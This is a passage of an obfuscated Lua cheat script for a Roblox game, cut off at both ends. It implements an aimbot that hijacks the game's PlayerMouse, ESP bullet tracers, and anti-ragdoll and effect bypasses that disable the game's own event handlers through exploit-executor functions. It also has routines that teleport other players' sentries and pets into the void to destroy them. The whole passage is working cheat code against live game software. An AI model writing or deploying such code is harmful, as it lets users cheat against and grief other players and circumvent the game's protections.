      local onT33getattributechangedsignalblocktoolsconnect = function()
        if getCharacter() and settings.antiGummyBear and actions._cf302 then
          actions._cf302(p_508)
        end
      end
      local onT33getattributechangedsignalwebconnect = function()
        if not getCharacter() then
          return
        end
        local v_905 = localPlayer2:GetAttribute("Web")
        if v_905 == nil or v_905 == false then
          return
        end
        if
          settings.webbypass
          and actions._cf303
          and not p_508:FindFirstChild("Web Slinger")
        then
          actions._cf303(p_508)
        end
      end
      fn_229(
        p_508
          :GetAttributeChangedSignal("BlockTools")
          :Connect(onT33getattributechangedsignalblocktoolsconnect)
      )
      fn_229(p_508:GetAttributeChangedSignal("Web"):Connect(onT33getattributechangedsignalwebconnect))
      fn_229(
        p_508
          :GetAttributeChangedSignal("BackpackReady")
          :Connect(onT33getattributechangedsignalblocktoolsconnect)
      )
    end
    trackConnection2(localPlayer2:GetAttributeChangedSignal("RagdollEndTime"):Connect(actions._cf300))
    trackConnection2(localPlayer2:GetAttributeChangedSignal("Ragdoll"):Connect(actions._cf300))
    if localPlayer2.Character then
      task.spawn(function()
        task.wait(0.2)
        actions._cf288(localPlayer2.Character)
      end)
    end
    task.spawn(function()
      while running2 do
        task.wait(0.15)
        if settings.antiAdminPanel then
          actions._cf301()
        end
        actions._cf286()
      end
    end)
    task.spawn(function()
      while running2 do
        task.wait(0.1)
        if settings.antiRagdoll then
          local v_906 = localPlayer2:GetAttribute("RagdollEndTime") or 0
          if world2:GetServerTimeNow() < v_906 then
            state2.ragUntil = math.max(state2.ragUntil or 0, v_906)
            localPlayer2:SetAttribute("RagdollEndTime", 0)
            state2.ragWindow = tick() + 2
          end
          local ragWindow2 = state2.ragWindow
          local v_907
          if ragWindow2 then
            local ragWindow3 = state2.ragWindow
            v_907 = tick() < ragWindow3
          else
            v_907 = ragWindow2
          end
          if v_907 then
            actions.ragdollCleanup(false)
          end
        end
      end
    end)
    do
      local heartbeat7 = runService3.Heartbeat
      local connect8 = heartbeat7.Connect
      local antiRagdollCallback = profiler:Wrap("Anti ragdoll callback", function()
        if not (running2 and settings.antiRagdoll) then
          return
        end
        if state2.resetting then
          return
        end
        local character31 = localPlayer2.Character
        local v_908 = character31 and character31:FindFirstChildOfClass("Humanoid")
        if not (v_908 and character31:FindFirstChild("HumanoidRootPart")) then
          return
        end
        local v_909 = tick()
        if actions._cf233(v_908) then
          state2.ragWindow = v_909 + 1
        end
        if state2.ragWindow and v_909 < state2.ragWindow + 0.7 then
          local v_910 = state2.ragDeep == true
          local v_911
          if v_910 then
            v_911 = v_910
          else
            v_911 = v_909 - (state2.ragDeepT or 0) > 0.5
          end
          if v_911 then
            state2.ragDeep = false
            state2.ragDeepT = v_909
          end
          actions.ragdollCleanup(v_911)
        else
          actions._cf291()
          if not state2.cleaned then
            state2.cleaned = true
            actions._cf294()
            actions._cf290(character31)
          end
        end
      end, "elapsed")
      trackConnection2(connect8(heartbeat7, antiRagdollCallback))
    end
    do
      local v_912 = nil
      local v_913 = nil
      local running3 = Enum.HumanoidStateType.Running
      local freefall = Enum.HumanoidStateType.Freefall
      local runningNoPhysics = Enum.HumanoidStateType.RunningNoPhysics
      local function fn_232(p_514, p_515)
        p_514 = p_514 and p_514:FindFirstChild("HumanoidRootPart")
        p_514 = p_514 and p_514:FindFirstChild("Running")
        if p_515 then
          if p_514 and v_912 ~= p_514 then
            if v_912 then
              local function fn_230()
                local v_914 = v_912
                local v_915 = v_913
                local num_73
                if v_913 then
                  num_73 = v_915
                else
                  num_73 = 0.65
                end
                v_914.Volume = num_73
              end
              fn_230()
            end
            local volume = p_514.Volume
            v_912 = p_514
            v_913 = volume
          end
          if p_514 and p_514.Volume ~= 0 then
            p_514.Volume = 0
          end
        elseif v_912 then
          local function fn_231()
            if v_912.Parent then
              v_912.Volume = v_913 or 0.65
            end
          end
          fn_231()
          v_912 = nil
          v_913 = nil
        end
      end
      state2.muteWalkActive = false
      local heartbeat8 = runService3.Heartbeat
      local connect9 = heartbeat8.Connect
      local muteWalk = profiler:Wrap("Mute walk", function()
        if not running2 then
          return
        end
        local character32 = localPlayer2.Character
        if
          not (
            settings.muteWalk
            and character32 ~= nil
            and character32:FindFirstChild("Invisibility Cloak") ~= nil
          )
        then
          if state2.muteWalkActive then
            state2.muteWalkActive = false
            fn_232(character32, false)
          end
          return
        end
        state2.muteWalkActive = true
        fn_232(character32, true)
        local humanoid11 = character32:FindFirstChildOfClass("Humanoid")
        if not humanoid11 then
          return
        end
        if humanoid11.MoveDirection.Magnitude < 0.05 then
          return
        end
        if humanoid11.Jump then
          return
        end
        local ragWindow4 = state2.ragWindow
        if ragWindow4 then
          local v_916 = state2.ragWindow + 0.7
          ragWindow4 = tick() < v_916
        end
        if ragWindow4 then
          return
        end
        local v_917 = humanoid11:GetState()
        if v_917 ~= running3 and v_917 ~= runningNoPhysics then
          return
        end
        local flag_57 = false
        local function fn_233()
          flag_57 = userInputService3:IsKeyDown(Enum.KeyCode.Space)
        end
        fn_233()
        if flag_57 then
          return
        end
        humanoid11:ChangeState(freefall)
      end, "elapsed")
      trackConnection2(connect9(heartbeat8, muteWalk))
    end
    do
      local replicatedStorage2 = services.ReplicatedStorage
      local lighting = game:GetService("Lighting")
      local function fn_234(p_516)
        local character33 = localPlayer2.Character
        if not character33 then
          return nil
        end
        local v_918 = character33:FindFirstChild(p_516)
        local v_919
        if v_918 then
          v_919 = v_918
        else
          v_919 = localPlayer2:FindFirstChild("Backpack")
            and localPlayer2.Backpack:FindFirstChild(p_516)
        end
        local humanoid12 = character33:FindFirstChildWhichIsA("Humanoid")
        if v_919 and humanoid12 and actions.equipTool(humanoid12, v_919) then
          return v_919
        end
        return nil
      end
      local v_920 = nil
      local function fn_235()
        local playerGui3 = localPlayer2:FindFirstChild("PlayerGui")
        return playerGui3 and playerGui3:FindFirstChild("Main")
      end
      local function fn_236(instance15)
        if not instance15 or instance15.Parent ~= fn_235() then
          return false
        end
        if not (instance15:IsA("ImageLabel") or instance15:IsA("ImageButton")) then
          return false
        end
        if instance15:GetAttribute("__AuShrunk") then
          return false
        end
        local num_74 = 0.01
        return math.abs(instance15.Rotation) > num_74
      end
      local function fn_237(p_517)
        if p_517 and not p_517:GetAttribute("__AuShrunk") then
          p_517:SetAttribute("__AuShrunk", true)
          p_517.Size = UDim2.fromOffset(6, 6)
        end
      end
      local function fn_238()
        if not settings.antiPaintball then
          return
        end
        task.spawn(function()
          for idx_48 = 1, 8 do
            local v_921 = fn_235()
            if v_921 then
              for _, el_134 in ipairs(v_921:GetChildren()) do
                if fn_236(el_134) then
                  fn_237(el_134)
                end
              end
              task.wait(0.05)
              continue
            end
            break
          end
        end)
      end
      local num_75 = 0
      local num_76 = 0
      local function fn_239(p_518)
        for _, el_135 in ipairs(lighting:GetChildren()) do
          if
            p_518[el_135.Name]
            and (el_135:IsA("ColorCorrectionEffect") or el_135:IsA("BlurEffect"))
          then
            el_135:Destroy()
          end
        end
      end
      local function fn_240(p_519, p_520)
        local v_922 = replicatedStorage2:FindFirstChild("Controllers")
          and replicatedStorage2.Controllers:FindFirstChild("ItemController")
        v_922 = v_922 and v_922:FindFirstChild(p_519)
        local v_923 = v_922 and v_922:FindFirstChild(p_520)
        if v_923 and v_923:IsA("Sound") then
          v_923:Stop()
        end
      end
      local function fn_241()
        if v_462 then
          local v_924 = fn_110()
          if v_924 then
            v_924.moveFunction = v_462.originalMoveFunction
              or function(p_521, p_522, p_523)
                v_462:RequestMove(p_521, p_522, p_523)
              end
          end
        end
      end
      local function fn_242()
        return settings._d9ffa35e1a25 and tick() <= num_75
          or settings.antiBoogieBomb and tick() <= num_76
      end
      local function fn_244()
        if settings._d9ffa35e1a25 and tick() <= num_75 then
          fn_241()
          fn_239({ BeeBlur = true, Flashbang = true, ColorCorrection = true })
          fn_240("BeeLauncherController", "Buzzing")
        end
        if settings.antiBoogieBomb and tick() <= num_76 then
          fn_239({ DiscoEffect = true })
          fn_240("BoogieBombController", "BOOM")
        end
        if fn_242() and camera3 and camera3.FieldOfView ~= 70 then
          local function fn_243()
            camera3.FieldOfView = 70
          end
          fn_243()
        end
      end
      task.spawn(function()
        if not game:IsLoaded() then
          game.Loaded:Wait()
        end
        v_920 = tbl_55.wait("UseItem")
        if not v_920 then
          local function fn_245()
          end
          fn_245()
          return
        end
        state2.useItemRemote = v_920
        task.spawn(function()
          local v_925 = tbl_55.wait("GrappleUse", nil, 20, 0.5)
          if v_925 then
            state2.grappleUseRemote = v_925
          end
        end)
        trackConnection2(v_920.OnClientEvent:Connect(function(p_524)
          if p_524 == "PaintballHitted" then
            fn_238()
          elseif p_524 == "Bee Attack" and settings._d9ffa35e1a25 then
            num_75 = tick() + 6
            fn_244()
            task.spawn(function()
              local v_926 = os.clock() + 0.8
              while os.clock() < v_926 do
                fn_240("BeeLauncherController", "Buzzing")
                task.wait()
              end
            end)
          elseif p_524 == "Boogie" and settings.antiBoogieBomb then
            num_76 = tick() + 11
            fn_244()
            task.spawn(function()
              local v_927 = os.clock() + 0.8
              while os.clock() < v_927 do
                fn_240("BoogieBombController", "BOOM")
                task.wait()
              end
            end)
          end
        end))
        task.defer(function()
          local function fn_246()
            actions.effectGuards()
          end
          fn_246()
        end)
      end)
      trackConnection2(lighting.ChildAdded:Connect(function(instance16)
        if not (instance16:IsA("ColorCorrectionEffect") or instance16:IsA("BlurEffect")) then
          return
        end
        if fn_242() then
          task.defer(function()
            if instance16.Parent then
              local function fn_247()
                instance16:Destroy()
              end
              fn_247()
            end
          end)
        end
      end))
      actions.effectGuards = function()
        if not (v_330 and v_920) then
          return
        end
        local v_928 = v_330(v_920.OnClientEvent)
        if type(v_928) ~= "table" then
          return
        end
        for _, el_136 in ipairs(v_928) do
          local v_929 = el_136.Function
          local v_930 = type(v_929) == "function"
          if v_930 then
            local v_931 = isourclosure and isourclosure(v_929)
            local v_932
            if v_931 then
              v_932 = v_931
            else
              v_932 = isexecutorclosure and isexecutorclosure(v_929)
            end
            v_930 = not v_932
          end
          if v_930 then
            local v_933 = v_333(v_929)
            local str_37 = "table"
            if type(v_933) == str_37 then
              local flag_58 = false
              local flag_59 = false
              local flag_60 = false
              for _, el_137 in ipairs(v_933) do
                if el_137 == "Bee Attack" then
                  flag_58 = true
                elseif el_137 == "Boogie" then
                  flag_59 = true
                elseif el_137 == "PaintballHitted" then
                  flag_60 = true
                end
              end
              if flag_58 then
                if settings._d9ffa35e1a25 then
                  local function fn_248()
                    el_136:Disable()
                  end
                  fn_248()
                else
                  local function fn_249()
                    el_136:Enable()
                  end
                  fn_249()
                end
              end
              if flag_59 then
                if settings.antiBoogieBomb then
                  local function fn_250()
                    el_136:Disable()
                  end
                  fn_250()
                else
                  local function fn_251()
                    el_136:Enable()
                  end
                  fn_251()
                end
              end
              if flag_60 then
                if settings.antiPaintball then
                  local function fn_252()
                    el_136:Disable()
                  end
                  fn_252()
                else
                  local function fn_253()
                    el_136:Enable()
                  end
                  fn_253()
                end
              end
            end
          end
        end
      end
      actions.effectGuards = profiler:Wrap("Effect guards", actions.effectGuards, "elapsed")
      task.spawn(function()
        task.wait(1)
        actions.effectGuards()
      end)
      local function fn_255(p_525)
        local v_934 = p_525 or localPlayer2.Character
        if localPlayer2:GetAttribute("BlockTools") then
          actions._cf230()
          localPlayer2:SetAttribute("BlockTools", false)
        end
        local v_935 = v_934 and v_934.Parent
        if v_935 then
          local flag_61 = false
          v_935 = localPlayer2:GetAttribute("BackpackReady") == flag_61
        end
        if v_935 then
          v_934:SetAttribute("BackpackReady", true)
        end
        local v_936 = workspace:FindFirstChild("GummyBear") or workspace:WaitForChild("GummyBear", 5)
        if v_936 and v_936.Parent then
          local function fn_254()
            v_936:Destroy()
          end
          fn_254()
        end
      end
      local function fn_257(p_526)
        local v_937 = p_526 or localPlayer2.Character
        if not (v_937 and v_937.Parent) then
          return
        end
        local humanoid13 = v_937:WaitForChild("Humanoid", 5)
        local humanoidRootPart5 = v_937:WaitForChild("HumanoidRootPart", 5)
        if not (humanoid13 and humanoidRootPart5) then
          return
        end
        if localPlayer2:GetAttribute("Web") then
          localPlayer2:SetAttribute("Web", false)
        end
        humanoid13.Sit = true
        humanoid13.PlatformStand = false
        humanoidRootPart5.CustomPhysicalProperties = PhysicalProperties.new(1, 0.3, 0.5)
        local webTargetAttch = humanoidRootPart5:FindFirstChild("WebTargetAttch")
        if webTargetAttch then
          webTargetAttch:Destroy()
        end
        for _, el_138 in ipairs(v_937:GetDescendants()) do
          if
            el_138:IsA("RopeConstraint")
            or el_138:IsA("WeldConstraint")
            or el_138:IsA("AlignPosition")
            or el_138:IsA("AlignOrientation")
            or el_138:IsA("SpringConstraint")
            or el_138:IsA("BallSocketConstraint") and not actions._cf293(el_138)
          then
            el_138:Destroy()
          end
        end
        humanoid13:ChangeState(Enum.HumanoidStateType.Running)
        task.delay(0.2, function()
          if humanoid13.Parent and humanoid13.Sit and not humanoid13.SeatPart then
            humanoid13.Sit = false
            local function fn_256()
              humanoid13:ChangeState(Enum.HumanoidStateType.GettingUp)
            end
            fn_256()
          end
        end)
      end
      actions._cf302 = fn_255
      actions._cf303 = fn_257
      trackConnection2(localPlayer2:GetAttributeChangedSignal("Web"):Connect(function()
        if not settings.webbypass then
          return
        end
        local v_938 = localPlayer2:GetAttribute("Web")
        if v_938 == nil or v_938 == false then
          return
        end
        local character34 = localPlayer2.Character
        if not character34 then
          return
        end
        if character34:FindFirstChild("Web Slinger") then
          return
        end
        fn_257(character34)
      end))
      trackConnection2(localPlayer2:GetAttributeChangedSignal("BlockTools"):Connect(function()
        if settings.antiGummyBear then
          fn_255(localPlayer2.Character)
        end
      end))
      local function fn_258(p_527)
        if not p_527 or not p_527:IsA("BasePart") then
          return false
        end
        local v_939 = p_527.Name:match("^Sentry_(%d+)$")
          or p_527.Name:match("^SentryCandy_(%d+)$")
        return v_939 ~= nil and v_939 ~= tostring(localPlayer2.UserId)
      end
      local function fn_260(p_528)
        if fn_258(p_528) then
          local function fn_259()
            p_528.CanCollide = false
          end
          fn_259()
        end
      end
      local function fn_261(p_529)
        if localPlayer2:GetAttribute("Stealing") ~= nil then
          return false
        end
        if actions._cf241 and actions._cf241() then
          return false
        end
        if not fn_258(p_529) then
          return false
        end
        fn_260(p_529)
        local setupFrame = p_529:FindFirstChild("SetupFrame")
        setupFrame = setupFrame and setupFrame:FindFirstChild("MainFrame")
        local v_940 = setupFrame and setupFrame:FindFirstChild("Time")
        if not (v_940 and v_940:IsA("TextLabel")) then
          return false
        end
        local v_941 = tostring(v_940.Text or ""):gsub("^%s+", ""):gsub("%s+$", "")
        return v_941 ~= "" and string.find(v_941, "^%d+s!$") ~= nil
      end
      local function fn_264(p_530, target13)
        local lookVector = target13.CFrame.LookVector
        local v_942 = target13.Position + lookVector * 4 + Vector3.new(0, 1.2, 0)
        local function fn_262()
          p_530.AssemblyLinearVelocity = Vector3.zero
        end
        fn_262()
        local function fn_263()
          p_530.CFrame = CFrame.lookAt(v_942, v_942 + lookVector)
        end
        fn_263()
      end
      local v_943 = setmetatable({}, { __mode = "k" })
      local flag_62 = false
      local flag_63 = false
      local function fn_265(target14)
        if v_943[target14] or flag_62 or flag_63 or not fn_261(target14) then
          return
        end
        flag_62 = true
        v_943[target14] = true
        task.spawn(function()
          local num_77 = 0
          while true do
            if num_77 < 12 and settings._e0a17647feba then
              if not (not target14 or not target14.Parent or not fn_261(target14)) then
                local character35 = localPlayer2.Character
                local v_944 = character35 and character35:FindFirstChild("HumanoidRootPart")
                local v_945 = character35 and character35:FindFirstChildOfClass("Humanoid")
                if not (not v_944 or not v_945 or v_945.Health <= 0) then
                  if
                    not (
                      (function()
                        return (target14.Position - v_944.Position).Magnitude
                      end)() > 220
                    )
                  then
                    fn_260(target14)
                    fn_264(target14, v_944)
                    if not (not target14 or not target14.Parent or not fn_261(target14)) then
                      local v_946 = fn_234("Bat")
                      local v_947 = character35:FindFirstChild("Bat") or v_946
                      if v_947 then
                        actions.activateTool(v_947)
                      end
                      task.wait(0.03)
                      if target14 and target14.Parent and fn_261(target14) then
                        fn_260(target14)
                        fn_264(target14, v_944)
                      end
                      num_77 += 1
                      task.wait(0.09)
                      continue
                    end
                  end
                end
              end
            end
            break
          end
          v_943[target14] = nil
          flag_62 = false
        end)
      end
      actions._cf304 = function(instance17)
        if not settings._e0a17647feba or not fn_258(instance17) then
          return
        end
        fn_260(instance17)
        task.spawn(function()
          local v_948 = os.clock() + 20
          while true do
            if settings._e0a17647feba and instance17 and instance17.Parent and os.clock() < v_948 then
              if fn_261(instance17) then
                fn_265(instance17)
                break
              else
                task.wait(0.3)
                continue
              end
            end
            break
          end
        end)
      end
      actions._cf305 = function()
        for _, el_139 in ipairs(world2:GetChildren()) do
          actions._cf304(el_139)
        end
      end
      actions._cf306 = function(p_531)
        if not p_531 or not p_531:IsA("Model") then
          return false
        end
        local v_949 = p_531.Name:match("^PlayerName_(.+)_Doge$")
        if not v_949 or v_949 == "" then
          return false
        end
        return v_949 ~= localPlayer2.Name and v_949 ~= localPlayer2.DisplayName
      end
      local v_950 = setmetatable({}, { __mode = "k" })
      local getPrimaryPart = function(p_532)
        return p_532.PrimaryPart
          or p_532:FindFirstChild("HumanoidRootPart")
          or p_532:FindFirstChildWhichIsA("BasePart")
      end
      local function fn_267(p_533)
        for _, el_140 in ipairs(p_533:GetDescendants()) do
          if el_140:IsA("BasePart") then
            local function fn_266()
              el_140.CanCollide = false
            end
            fn_266()
          end
        end
      end
      local function fn_268(instance18)
        if localPlayer2:GetAttribute("Stealing") ~= nil then
          return false
        end
        if actions._cf241 and actions._cf241() then
          return false
        end
        if not actions._cf306(instance18) or not instance18.Parent then
          return false
        end
        local humanoid14 = instance18:FindFirstChildOfClass("Humanoid")
        return humanoid14 ~= nil and humanoid14.Health > 0
      end
      local function fn_271(p_534, target15)
        local v_951 = getPrimaryPart(p_534)
        if not v_951 then
          return
        end
        local lookVector2 = target15.CFrame.LookVector
        local v_952 = target15.Position + lookVector2 * 4 + Vector3.new(0, 1, 0)
        local function fn_269()
          v_951.AssemblyLinearVelocity = Vector3.zero
        end
        fn_269()
        local function fn_270()
          p_534:PivotTo(CFrame.lookAt(v_952, v_952 + lookVector2))
        end
        fn_270()
      end
      local function fn_273(p_535)
        if v_950[p_535] or flag_63 or flag_62 or not fn_268(p_535) then
          return
        end
        flag_63 = true
        v_950[p_535] = true
        task.spawn(function()
          local heartbeat9 = runService3.Heartbeat
          local connect10 = heartbeat9.Connect
          local dogeDefense = profiler:Wrap("Doge defense", function()
            if not fn_268(p_535) then
              return
            end
            local character36 = localPlayer2.Character
            character36 = character36 and character36:FindFirstChild("HumanoidRootPart")
            if character36 then
              fn_271(p_535, character36)
            end
          end, "elapsed")
          local v_953 = connect10(heartbeat9, dogeDefense)
          local v_954 = os.clock() + 10
          while true do
            if settings.antiAttackDoge and os.clock() < v_954 then
              if fn_268(p_535) then
                local character37 = localPlayer2.Character
                local v_955 = character37 and character37:FindFirstChild("HumanoidRootPart")
                local v_956 = character37 and character37:FindFirstChildOfClass("Humanoid")
                if not (not v_955 or not v_956 or v_956.Health <= 0) then
                  local v_957 = getPrimaryPart(p_535)
                  if v_957 then
                    if
                      not (
                        (function()
                          return (v_957.Position - v_955.Position).Magnitude
                        end)() > 220
                      )
                    then
                      fn_267(p_535)
                      fn_271(p_535, v_955)
                      local v_958 = fn_234("Bat")
                      local v_959 = character37:FindFirstChild("Bat") or v_958
                      if v_959 then
                        actions.activateTool(v_959)
                      end
                      task.wait(0.1)
                      continue
                    end
                  end
                end
              end
            end
            break
          end
          local function fn_272()
            v_953:Disconnect()
          end
          fn_272()
          v_950[p_535] = nil
          flag_63 = false
        end)
      end
      actions._cf307 = function(instance19)
        if not settings.antiAttackDoge or not actions._cf306(instance19) then
          return
        end
        fn_267(instance19)
        task.spawn(function()
          local num_78 = 26
          local v_960 = os.clock() + num_78
          while true do
            if settings.antiAttackDoge and instance19 and instance19.Parent and os.clock() < v_960 then
              if fn_268(instance19) then
                fn_273(instance19)
                break
              else
                task.wait(0.3)
                continue
              end
            end
            break
          end
        end)
      end
      --// V2: Void Drop method - no Bat required
      local voidTargets = setmetatable({}, { __mode = "k" })
      local function voidDropPart(part)
        if not part or not part.Parent then return end
        pcall(function() part.CanCollide = false end)
        pcall(function() part.Anchored = false end)
        pcall(function() part.AssemblyLinearVelocity = Vector3.new(0, -500, 0) end)
        pcall(function() part.CFrame = CFrame.new(0, -8000, 0) end)
        pcall(function() part.Anchored = true end)
      end
      local function voidDropTarget(target, keepAlive)
        if not target or voidTargets[target] then return end
        voidTargets[target] = true
        task.spawn(function()
          local deadline = os.clock() + keepAlive
          while target.Parent and os.clock() < deadline do
            local primary
            if target:IsA("BasePart") then
              primary = target
            elseif target:IsA("Model") then
              primary = target.PrimaryPart or target:FindFirstChild("HumanoidRootPart") or target:FindFirstChildWhichIsA("BasePart")
            end
            if primary then
              voidDropPart(primary)
              if target:IsA("Model") then
                for _, part in ipairs(target:GetDescendants()) do
                  if part:IsA("BasePart") and part ~= primary then
                    pcall(function() part.CanCollide = false end)
                  end
                end
              end
            end
            task.wait(0.15)
          end
          voidTargets[target] = nil
        end)
      end
      actions.voidKillSentry = function(inst)
        if not settings.autoDestroySentryV2 then return end
        if inst and inst:IsA("BasePart") and (inst.Name:match("^Sentry_(%d+)$") or inst.Name:match("^SentryCandy_(%d+)$")) then
          local id = inst.Name:match("_(%d+)$")
          if id and id ~= tostring(localPlayer2.UserId) then
            voidDropTarget(inst, 20)
          end
        end
      end
      actions.voidKillDoge = function(inst)
        if not settings.autoDestroyDogeV2 then return end
        if inst and inst:IsA("Model") then
          local owner = inst.Name:match("^PlayerName_(.+)_Doge$")
          if owner and owner ~= localPlayer2.Name and owner ~= localPlayer2.DisplayName then
            voidDropTarget(inst, 30)
          end
        end
      end
      actions.voidScanAll = function()
        if settings.autoDestroySentryV2 or settings.autoDestroyDogeV2 then
          for _, child in ipairs(world2:GetChildren()) do
            actions.voidKillSentry(child)
            actions.voidKillDoge(child)
          end
        end
      end
      actions._cf308 = function()
        if not settings.antiAttackDoge then
          return
        end
        for _, el_141 in ipairs(world2:GetChildren()) do
          actions._cf307(el_141)
        end
      end
      trackConnection2(world2.ChildAdded:Connect(function(p_536)
        actions._cf304(p_536)
        actions._cf307(p_536)
        actions.voidKillSentry(p_536)
        actions.voidKillDoge(p_536)
      end))
      if settings._e0a17647feba then
        actions._cf305()
      end
      if settings.antiAttackDoge then
        actions._cf308()
      end
      if settings.autoDestroySentryV2 or settings.autoDestroyDogeV2 then
        actions.voidScanAll()
      end
      trackConnection2(camera3:GetPropertyChangedSignal("FieldOfView"):Connect(function()
        if fn_242() and camera3.FieldOfView ~= 70 then
          local function fn_274()
            camera3.FieldOfView = 70
          end
          fn_274()
        end
      end))
      local rec_54 = { ["Body Swap Potion"] = true, ["Grapple Hook"] = true }
      local tbl_118 = {}
      for _, el_142 in ipairs({
        "Blackhole Bomb",
        "BlowDryer",
        "Candy Launcher",
        "Candycane Bow",
        "Christmas Launcher",
        "Freeze Ray",
        "Gravity Gun",
        "Hunter Crossbow",
        "Jelly Gun",
        "Laser Cape",
        "Lava Blaster",
        "Paintball Gun",
        "Pumpkin Launcher",
        "Radioactive Airstrike",
        "Sabuk Bepak",
        "Sandal Jepit",
        "Slingshot",
        "Snowball",
        "Snowball Cannon",
        "Summer Soaker",
        "Super-GLS33",
        "Taser Gun",
        "Tripple Plungers",
        "Web Slinger",
        "Wormhole Tunneler",
        "Zombie Blaster",
      }) do
        tbl_118[el_142] = true
      end
      local tbl_119 = {}
      local function fn_275(p_537)
        if rec_54[p_537] then
          return false
        end
        local v_961 = tbl_119[p_537]
        if v_961 ~= nil then
          return v_961
        end
        local v_962 = tbl_118[p_537] == true
        local v_963
        if typeof(getscriptbytecode) == "function" then
          local tbl_120 = replicatedStorage2:FindFirstChild("Items")
          tbl_120 = tbl_120 and tbl_120:FindFirstChild(p_537)
          if tbl_120 then
            local flag_64 = false
            for _, el_143 in ipairs(tbl_120:GetDescendants()) do
              if
                el_143:IsA("LocalScript")
                or el_143:IsA("ModuleScript")
                or (el_143:IsA("Script") and el_143.RunContext == Enum.RunContext.Client)
              then
                local okBc, v_964 = pcall(getscriptbytecode, el_143)
                if okBc and type(v_964) == "string" and v_964:find("PlayerMouse", 1, true) then
                  flag_64 = true
                  break
                end
              end
            end
            v_963 = flag_64
          else
            v_963 = v_962
          end
        else
          v_963 = v_962
        end
        tbl_119[p_537] = v_963
        return v_963
      end
      actions._cf309 = fn_275
      local flag_65 = true
      local v_965 = require(replicatedStorage2.Packages.PlayerMouse)
      if flag_65 then
        local str_38 = "table"
        flag_65 = type(v_965) == str_38
      end
      if flag_65 then
        local num_79 = 0
        local heartbeat10 = runService3.Heartbeat
        local connect11 = heartbeat10.Connect
        local aimbot = profiler:Wrap("Aimbot", function()
          if not running2 or not settings._2f1d172c5f99 then
            return
          end
          local character38 = localPlayer2.Character
          local v_966 = character38 and character38:FindFirstChild("HumanoidRootPart")
          character38 = character38 and character38:FindFirstChildOfClass("Tool")
          if not (v_966 and character38) then
            return
          end
          if not fn_275(character38.Name) then
            return
          end
          local aimTarget2 = state2.aimTarget
          local v_967 = not aimTarget2 or not aimTarget2.Parent
          if not v_967 then
            v_967 = tick() - (state2.aimScan or 0) >= 0.05
          end
          if v_967 then
            state2.aimScan = tick()
            local huge14 = math.huge
            local v_968 = nil
            for _, el_144 in ipairs(players2:GetPlayers()) do
              if el_144 ~= localPlayer2 and el_144.Character then
                local humanoidRootPart6 = el_144.Character:FindFirstChild("HumanoidRootPart")
                if humanoidRootPart6 then
                  local magnitude16 = (v_966.Position - humanoidRootPart6.Position).Magnitude
                  if magnitude16 < huge14 then
                    huge14 = magnitude16
                    v_968 = humanoidRootPart6
                  end
                end
              end
            end
            state2.aimTarget = v_968
            aimTarget2 = v_968
          end
          if aimTarget2 and aimTarget2.Parent then
            state2.aimHold = aimTarget2
            v_965.Hit = CFrame.new(aimTarget2.Position)
            v_965.Target = aimTarget2
            if settings._5fd1227f8648 and tick() - num_79 >= 0.1 then
              num_79 = tick()
              actions.activateTool(character38)
            end
          else
            state2.aimHold = nil
          end
        end, "elapsed")
        trackConnection2(connect11(heartbeat10, aimbot))
        local onT8connect = function()
          local aimHold2 = state2.aimHold
          if not aimHold2 then
            return
          end
          if not (running2 and settings._2f1d172c5f99) then
            state2.aimHold = nil
            return
          end
          local character39 = localPlayer2.Character
          character39 = character39 and character39:FindFirstChildOfClass("Tool")
          if not (character39 and fn_275(character39.Name)) then
            state2.aimHold = nil
            return
          end
          if not aimHold2.Parent then
            state2.aimHold = nil
            return
          end
          v_965.Hit = CFrame.new(aimHold2.Position)
          v_965.Target = aimHold2
        end
        local function fn_276()
          local v_969 = runService3.PreRender or runService3.RenderStepped
          if v_969 then
            trackConnection2(v_969:Connect(onT8connect))
          end
        end
        fn_276()
        trackConnection2(runService3.Stepped:Connect(onT8connect))
      end
    end
    do
      local tbl_121 = {}
      local function fn_277()
        local camera9 = world2.CurrentCamera
        if not camera9 then
          return nil
        end
        local v_970 = camera9:FindFirstChild("AH_TRACERS")
        if not v_970 then
          do
            local folder2 = Instance.new("Folder")
            folder2.Name = "AH_TRACERS"
            folder2:SetAttribute("__AH", true)
            folder2.Parent = camera9
            v_970 = folder2
          end
        end
        return v_970
      end
      actions._cf310 = function()
        local camera10 = world2.CurrentCamera
        local v_971 = camera10 and camera10:FindFirstChild("AH_TRACERS")
        if v_971 then
          local function fn_278()
            v_971:Destroy()
          end
          fn_278()
        end
        table.clear(tbl_121)
      end
      local function fn_279(p_538, p_539)
        local part2 = Instance.new("Part")
        local flag_66 = false
        part2.Anchored = true
        part2.CanCollide = false
        part2.CanQuery = false
        part2.CanTouch = flag_66
        part2.CastShadow = false
        part2.Transparency = 1
        part2.Size = Vector3.new(0.05, 0.05, 0.05)
        part2.CFrame = CFrame.new(p_538)
        part2:SetAttribute("__AH", true)
        part2.Parent = p_539
        local attachment = Instance.new("Attachment")
        attachment.Parent = part2
        return part2, attachment
      end
      local heartbeat11 = runService3.Heartbeat
      local connect12 = heartbeat11.Connect
      local tracerCleanup = profiler:Wrap("Tracer cleanup", function()
        if #tbl_121 == 0 then
          return
        end
        local startedAt22 = os.clock()
        for idx_49 = #tbl_121, 1, -1 do
          local v_972 = tbl_121[idx_49]
          if startedAt22 - v_972.startedAt >= 3 or not v_972.pa.Parent then
            local function fn_280()
              v_972.pa:Destroy()
            end
            fn_280()
            local function fn_281()
              v_972.pb:Destroy()
            end
            fn_281()
            table.remove(tbl_121, idx_49)
          end
        end
      end, "elapsed")
      trackConnection2(connect12(heartbeat11, tracerCleanup))
      local v_973 = setmetatable({}, { __mode = "k" })
      trackConnection2(world2.ChildAdded:Connect(function(target16)
        if not (settings.miscESP and settings.bulletTracers) then
          return
        end
        if not target16:IsA("BasePart") then
          return
        end
        if #tbl_121 >= 40 then
          return
        end
        if target16.Name ~= "Part" then
          return
        end
        local character40 = localPlayer2.Character
        local v_974 = character40 and character40:FindFirstChild("HumanoidRootPart")
        if not v_974 then
          return
        end
        local flag_67 = true
        local getPosition = function()
          return (target16.Position - v_974.Position).Magnitude
        end
        local v_975 = getPosition()
        if not flag_67 or v_975 > 340 then
          return
        end
        if v_973[target16] then
          return
        end
        v_973[target16] = true
        local tool2 = character40:FindFirstChildOfClass("Tool")
        tool2 = tool2 and tool2:FindFirstChild("Handle")
        tool2 = tool2 and tool2.Position or v_974.Position
        local v_976 = fn_277()
        if not v_976 then
          return
        end
        local str_39 = "table"
        local v_977 = typeof(CarbonTheme) == str_39 and typeof(CarbonTheme.Accent) == "Color3" and CarbonTheme.Accent
          or Color3.fromRGB(120, 200, 255)
